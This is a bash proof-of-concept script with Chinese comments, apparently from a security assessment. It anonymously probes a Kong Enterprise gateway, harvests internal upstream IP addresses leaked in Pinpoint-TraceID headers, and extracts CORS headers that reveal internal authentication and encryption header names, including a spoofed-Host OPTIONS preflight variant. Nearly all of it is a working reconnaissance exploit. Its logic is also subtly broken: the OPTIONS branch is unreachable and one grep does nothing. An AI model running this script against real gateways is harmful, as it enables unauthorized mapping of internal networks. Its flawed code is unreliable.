#!/usr/bin/env bash
# Kong EE 根路径匿名泄露：上游实例内网 IP（Pinpoint-TraceID）+ SDP 内部鉴权/加密头契约
# 用法: bash kong_ee_pinpoint_traceid_internal_ip_expose.sh <HOST> [次数] [间隔秒]
# 要点: 一律 --noproxy '*' 直连，走代理会 502 假阴性。

HOST="${1:?usage: $0 <HOST> [N] [SLEEP]}"
N="${2:-4}"
S="${3:-3}"

echo "[*] 0) 解析"
getent hosts "$HOST" || true

echo "[*] 1) 基线：确认 Kong 指纹 + 根路径有内容"
curl -sS --noproxy '*' -m 15 -D /tmp/kong_hdr0 -o /tmp/kong_body0 \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0' \
  "http://$HOST/" || { echo "[-] 连接失败（先排除代理/端口）"; exit 1; }
cat /tmp/kong_hdr0 | tr -d '\r'
echo "--- body ($(wc -c < /tmp/kong_body0) bytes): $(head -c 200 /tmp/kong_body0)"
grep -qi '"'"'kong'"'"' /dev/null 2>/dev/null

echo "[*] 2) 连打 $N 次，收集 TraceID 中的内网 IP（每次间隔 ${S}s）"
for i in $(seq 1 "$N"); do
  curl -sS --noproxy '*' -m 15 -D "/tmp/kong_hdr.$i" -o /dev/null \
    -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0' \
    "http://$HOST/"
  echo "--- req $i"
  grep -iE '^(HTTP/|Server|Via|Pinpoint-TraceID|TraceID|Content-Length):' "/tmp/kong_hdr.$i" | tr -d '\r'
  grep -i '^Access-Control-Allow-Headers:' "/tmp/kong_hdr.$i" | tr -d '\r'
  sleep "$S"
done

echo "[*] 3) 汇总：去重后的上游内网 IP"
cat /tmp/kong_hdr.* 2>/dev/null | tr -d '\r' \
  | grep -iE '^(Pinpoint-TraceID|TraceID):' \
  | grep -oE '10\.[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}' | sort -u

echo "[*] 判据: 200 + 小体积 body + Server: kong/*-enterprise-edition"
echo "[*]       且 TraceID 内网 IP 出现 >=2 个不同值  => 上游多实例、逐个泄露"
echo "[*]       且 ACAH 含 sdp-app-id/sdp-user-id/auth-header-switch/Nd-CompanyId/X-Sdp-Fp => 鉴权头契约泄露"

# ================= 追加：OPTIONS 预检变体（finding#605 / uc-gateway、uc-sso 路由）=================
# 为什么加这个：业务路径的 GET 会被数据面按源 IP 准入挂起，但 OPTIONS 预检由 Kong CORS 插件
# 直接应答（200 + Content-Length: 0），同样带 Pinpoint-TraceID 与完整 ACAH —— 前提最少、最稳。
# 用法: bash $0 --options <GATEWAY_IP> <vhost1> [vhost2 ...]
if [ "$HOST" = "--options" ]; then
  GW="${2:?need gateway ip}"; shift 2
  for vh in "$@"; do
    echo "== $vh"
    curl -sS --noproxy '*' -m 15 -D - -o /dev/null -X OPTIONS \
      -H "Host: $vh" -H 'Origin: https://zzq.example' \
      -H 'Access-Control-Request-Method: GET' \
      "http://$GW/" | tr -d '\r' | grep -iE '^(HTTP/|Server|Via|Pinpoint-TraceID|Access-Control-Allow-|Access-Control-Expose-)'
  done
  echo "[*] 判据: 200 + Pinpoint-TraceID 含内网 IP；ACAH 含 sdp-cipher-key / sdp-encryption-details"
  echo "[*]       => SDP 加密协商头契约泄露；ACAO:* => 任意源可读；ACAC:true => 跨源可带凭据"
fi
